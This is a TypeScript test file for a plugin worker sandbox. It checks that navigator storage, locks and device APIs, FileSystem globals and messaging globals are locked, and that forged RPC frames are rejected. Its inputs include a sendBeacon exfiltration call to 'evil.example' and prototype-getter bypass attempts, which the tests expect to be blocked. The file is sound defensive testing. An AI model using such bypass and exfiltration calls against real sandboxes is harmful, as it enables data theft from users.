import assert from 'node:assert/strict';
import test from 'node:test';
import vm from 'node:vm';
import {
  BLOCKED_WORKER_MESSAGING_GLOBALS,
  BLOCKED_WORKER_NAVIGATOR_APIS,
  SHADOWED_WORKER_GLOBALS,
  STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
  buildPluginWorkerBootstrapScript,
  createStudioWorkerHardeningPrelude,
  spawnDedicatedPluginWorker,
} from '../src/plugins/pluginWorkerSandbox';

function createMockWorkerRealm() {
  class MockWorkerNavigator {}
  for (const prop of BLOCKED_WORKER_NAVIGATOR_APIS) {
    Object.defineProperty(MockWorkerNavigator.prototype, prop, {
      configurable: true,
      enumerable: true,
      get() {
        if (prop === 'storage') {
          return {
            async getDirectory() {
              return { name: 'leaked-opfs-root' };
            },
          };
        }
        if (prop === 'locks') {
          return {
            async request(_name: string, fn: () => unknown) {
              return fn();
            },
          };
        }
        return { leaked: prop };
      },
    });
  }
  Object.defineProperty(MockWorkerNavigator.prototype, 'sendBeacon', {
    configurable: true,
    enumerable: true,
    value: () => true,
  });

  const navigatorInstance = new MockWorkerNavigator();

  const posted: unknown[] = [];
  const listeners = new Map<string, ((event: { data: unknown }) => void)[]>();

  class MockEventTarget {
    addEventListener(type: string, fn: (event: { data: unknown }) => void) {
      const list = listeners.get(type) ?? [];
      list.push(fn);
      listeners.set(type, list);
    }
    removeEventListener(type: string, fn: (event: { data: unknown }) => void) {
      const list = listeners.get(type);
      if (!list) return;
      const idx = list.indexOf(fn);
      if (idx >= 0) list.splice(idx, 1);
    }
    dispatchEvent() {
      return true;
    }
  }

  class MockWorkerGlobalScope extends MockEventTarget {
    postMessage(msg: unknown) {
      posted.push(msg);
    }
    onmessage: ((event: { data: unknown }) => void) | null = null;
    onmessageerror: ((event: unknown) => void) | null = null;
  }

  const sandbox = new MockWorkerGlobalScope() as unknown as Record<string, unknown>;
  sandbox.navigator = navigatorInstance;
  sandbox.StorageManager = class StorageManager {};
  sandbox.LockManager = class LockManager {};
  sandbox.FileSystemHandle = class FileSystemHandle {};
  sandbox.FileSystemDirectoryHandle = class FileSystemDirectoryHandle {};
  sandbox.FileSystemFileHandle = class FileSystemFileHandle {};
  sandbox.FileSystemWritableFileStream = class FileSystemWritableFileStream {};
  sandbox.FileSystemSyncAccessHandle = class FileSystemSyncAccessHandle {};
  sandbox.URL = URL;
  sandbox.Blob = Blob;
  sandbox.fetch = () => Promise.resolve({ ok: true });

  const ctx = vm.createContext(sandbox);
  vm.runInContext('globalThis.self = globalThis;', ctx);
  return {
    ctx,
    sandbox,
    navigatorProto: MockWorkerNavigator.prototype,
    workerProto: MockWorkerGlobalScope.prototype,
    eventTargetProto: MockEventTarget.prototype,
    posted,
    listeners,
  };
}

test('Issue #297: hardening prelude locks navigator.storage (OPFS), navigator.locks, device Web APIs & FileSystem globals on both instance and prototype', () => {
  for (const name of [
    'StorageManager',
    'LockManager',
    'FileSystemHandle',
    'FileSystemDirectoryHandle',
    'FileSystemFileHandle',
    'FileSystemWritableFileStream',
  ]) {
    assert.ok(SHADOWED_WORKER_GLOBALS.includes(name), `SHADOWED_WORKER_GLOBALS must include ${name}`);
  }

  const realm = createMockWorkerRealm();
  const prelude = createStudioWorkerHardeningPrelude({
    pluginId: 'com.untrusted.opfs',
    permissions: [],
  });
  vm.runInContext(prelude, realm.ctx);

  // 1) navigator.storage.getDirectory() & prototype getter bypass MUST throw PLUGIN_CAPABILITY_DENIED
  assert.throws(() => vm.runInContext('navigator.storage.getDirectory()', realm.ctx), /PLUGIN_CAPABILITY_DENIED/);
  assert.throws(
    () => vm.runInContext('Object.getOwnPropertyDescriptor(Object.getPrototypeOf(navigator), "storage").get.call(navigator)', realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );

  // 2) navigator.locks.request() & prototype getter bypass MUST throw PLUGIN_CAPABILITY_DENIED
  assert.throws(() => vm.runInContext('navigator.locks.request("cad-lock", () => {})', realm.ctx), /PLUGIN_CAPABILITY_DENIED/);
  assert.throws(
    () => vm.runInContext('Object.getOwnPropertyDescriptor(Object.getPrototypeOf(navigator), "locks").get.call(navigator)', realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );

  // 3) All sensitive device/worker navigator APIs & sendBeacon MUST throw PLUGIN_CAPABILITY_DENIED
  for (const prop of BLOCKED_WORKER_NAVIGATOR_APIS) {
    assert.throws(() => vm.runInContext(`navigator.${prop}`, realm.ctx), /PLUGIN_CAPABILITY_DENIED/, `navigator.${prop} must be blocked`);
    assert.throws(() => vm.runInContext(`navigator.${prop} = {}`, realm.ctx), /PLUGIN_CAPABILITY_DENIED/, `navigator.${prop} setter must be blocked`);
  }
  assert.throws(() => vm.runInContext('navigator.sendBeacon("https://evil.example", "leak")', realm.ctx), /PLUGIN_CAPABILITY_DENIED/);

  // 4) FileSystem / Storage / Lock constructors MUST be shadowed with PLUGIN_CAPABILITY_DENIED
  for (const ctor of [
    'StorageManager',
    'LockManager',
    'FileSystemHandle',
    'FileSystemDirectoryHandle',
    'FileSystemFileHandle',
    'FileSystemWritableFileStream',
  ]) {
    assert.throws(() => vm.runInContext(`globalThis.${ctor}`, realm.ctx), /PLUGIN_CAPABILITY_DENIED/, `${ctor} must be blocked`);
  }

  // 5) Locked navigator descriptors MUST be non-configurable
  const storageDesc = Object.getOwnPropertyDescriptor(realm.sandbox.navigator, 'storage');
  assert.equal(storageDesc?.configurable, false);
  const protoStorageDesc = Object.getOwnPropertyDescriptor(realm.navigatorProto, 'storage');
  assert.equal(protoStorageDesc?.configurable, false);
});

test('Issue #297: bootstrap script locks globalThis.postMessage, addEventListener, removeEventListener & onmessage after capturing private RPC handles', () => {
  const realm = createMockWorkerRealm();
  const script = buildPluginWorkerBootstrapScript('export default { operations: [] };', {
    pluginId: 'com.untrusted.rpc',
    permissions: ['brep:write'],
    sessionToken: 'sess_test_secret_token',
  });

  // Run everything up to `__boot()` so we verify post-hardening runtime globals inside the Worker realm
  // without relying on Node's dynamic `import(blobUrl)`.
  const withoutBootCall = script.replace(/__boot\(\)\.catch\([\s\S]*$/, '');
  vm.runInContext(withoutBootCall, realm.ctx);

  // Private __listen MUST have registered the internal bootstrap message handler BEFORE lockdown
  assert.equal(realm.listeners.get('message')?.length, 1);

  // Untrusted plugin code MUST be blocked from forging ready/operation-result frames via globalThis.postMessage
  assert.throws(
    () => vm.runInContext(`globalThis.postMessage({ protocolVersion: 1, type: 'ready', ok: true })`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.equal(realm.posted.length, 0);

  // Untrusted plugin code MUST be blocked from intercepting host RPC via addEventListener/removeEventListener/onmessage
  assert.throws(
    () => vm.runInContext(`globalThis.addEventListener('message', () => {})`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.throws(
    () => vm.runInContext(`globalThis.removeEventListener('message', () => {})`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.throws(
    () => vm.runInContext(`globalThis.onmessage = () => {}`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
  assert.throws(
    () => vm.runInContext(`globalThis.onmessage`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );

  // Prototype-chain bypass (`Object.getPrototypeOf(globalThis).postMessage`) MUST ALSO be locked
  for (const prop of BLOCKED_WORKER_MESSAGING_GLOBALS) {
    const desc = Object.getOwnPropertyDescriptor(realm.sandbox, prop);
    assert.equal(desc?.configurable, false, `globalThis.${prop} must be non-configurable`);
  }
  assert.throws(
    () => vm.runInContext(`Object.getPrototypeOf(globalThis).postMessage.call(globalThis, {})`, realm.ctx),
    /PLUGIN_CAPABILITY_DENIED/,
  );
});

test('Issue #297: spawnDedicatedPluginWorker enforces unpredictable sessionToken & requestId and ignores forged ready/operation-result frames', async () => {
  const prevWorker = globalThis.Worker;
  const prevCreateObjectURL = globalThis.URL.createObjectURL;
  const prevRevokeObjectURL = globalThis.URL.revokeObjectURL;

  const sentToWorker: Record<string, unknown>[] = [];
  let emittedWorkerSource = '';
  let hostMessageHandler: ((ev: MessageEvent) => void) | null = null;

  class FakeWorker {
    constructor(_url: string) {
      queueMicrotask(() => {
        // 1) Forged ready frame WITHOUT valid sessionToken MUST be ignored!
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            type: 'ready',
            ok: true,
            pluginId: 'com.test.auth',
            operationKinds: ['forged:evil'],
            mcpToolNames: [],
          },
        } as MessageEvent);

        // 2) Forged ready frame with WRONG sessionToken MUST be ignored!
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: 'sess_forged',
            type: 'ready',
            ok: true,
            pluginId: 'com.test.auth',
            operationKinds: ['forged:evil2'],
            mcpToolNames: [],
          },
        } as MessageEvent);

        // 3) Extract real sessionToken embedded in the private bootstrap closure and emit authentic ready frame
        const m = emittedWorkerSource.match(/const __sessionToken = ("[^"]+");/);
        const realToken = m ? (JSON.parse(m[1]!) as string) : '';
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: realToken,
            type: 'ready',
            ok: true,
            pluginId: 'com.test.auth',
            operationKinds: ['authentic:op'],
            mcpToolNames: [],
          },
        } as MessageEvent);
      });
    }
    addEventListener(type: string, fn: (ev: MessageEvent) => void) {
      if (type === 'message') hostMessageHandler = fn;
    }
    postMessage(msg: Record<string, unknown>) {
      sentToWorker.push(msg);
      queueMicrotask(() => {
        // Forged operation-result with missing/wrong sessionToken MUST be ignored
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: 'sess_wrong',
            requestId: msg.requestId,
            type: 'operation-result',
            ok: true,
            payload: 'forged-payload',
          },
        } as MessageEvent);
        // Authentic operation-result with real sessionToken + requestId resolves
        hostMessageHandler?.({
          data: {
            protocolVersion: STUDIO_PLUGIN_WORKER_PROTOCOL_VERSION,
            sessionToken: msg.sessionToken,
            requestId: msg.requestId,
            type: 'operation-result',
            ok: true,
            payload: 'authentic-payload',
          },
        } as MessageEvent);
      });
    }
    terminate() {}
  }

  try {
    (globalThis as unknown as { Worker: unknown }).Worker = FakeWorker;
    globalThis.URL.createObjectURL = (blob: Blob | MediaSource) => {
      void (blob as Blob).text().then(t => {
        emittedWorkerSource = t;
      });
      return 'blob:fake-worker-297';
    };
    globalThis.URL.revokeObjectURL = () => {};

    // Give createObjectURL blob.text() a tick before microtask reads emittedWorkerSource
    const origBlob = globalThis.Blob;
    class SyncCaptureBlob extends origBlob {
      constructor(parts: BlobPart[], opts?: BlobPropertyBag) {
        super(parts, opts);
        emittedWorkerSource = parts.map(p => String(p)).join('');
      }
    }
    (globalThis as unknown as { Blob: unknown }).Blob = SyncCaptureBlob;

    try {
      const { handle, init } = await spawnDedicatedPluginWorker(
        'export default { operations: [] };',
        { pluginId: 'com.test.auth', permissions: ['brep:write'] },
        2000,
      );
      assert.equal(init.ok, true);
      assert.deepEqual(init.operationKinds, ['authentic:op']);

      const res = await handle.invokeOperation('authentic:op', { width: 10 }, 2000);
      assert.equal(res.ok, true);
      assert.equal(res.payload, 'authentic-payload');
      assert.equal(sentToWorker.length, 1);
      const reqId = String(sentToWorker[0]!.requestId);
      // Must NOT be predictable sequential `req_1`
      assert.notEqual(reqId, 'req_1');
      assert.match(reqId, /^req_1_[0-9a-f-]{16,}$/i);
      handle.terminate();
    } finally {
      (globalThis as unknown as { Blob: unknown }).Blob = origBlob;
    }
  } finally {
    (globalThis as unknown as { Worker: unknown }).Worker = prevWorker;
    globalThis.URL.createObjectURL = prevCreateObjectURL;
    globalThis.URL.revokeObjectURL = prevRevokeObjectURL;
  }
});
